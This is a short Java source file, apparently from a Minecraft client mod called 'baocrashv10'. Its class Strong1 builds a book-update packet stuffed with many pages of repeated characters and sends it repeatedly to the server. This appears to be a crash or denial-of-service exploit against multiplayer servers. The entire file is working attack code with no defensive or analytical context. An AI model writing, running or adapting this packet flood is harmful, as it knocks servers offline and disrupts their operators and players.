package com.baosmp.baocrashv10.modules;
import net.minecraft.network.packet.c2s.play.BookUpdateC2SPacket;
import com.baosmp.baocrashv10.helpers.PacketHelper;
import java.util.*;
public class Strong1 {
    public static void send(int packets, int chars, int pages) {
        List<String> list = new ArrayList<>();
        String c = "A".repeat(Math.min(chars, 1024));
        for (int i = 0; i < pages; i++) list.add(c);
        BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(-1, list, Optional.of("xynis"));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }
}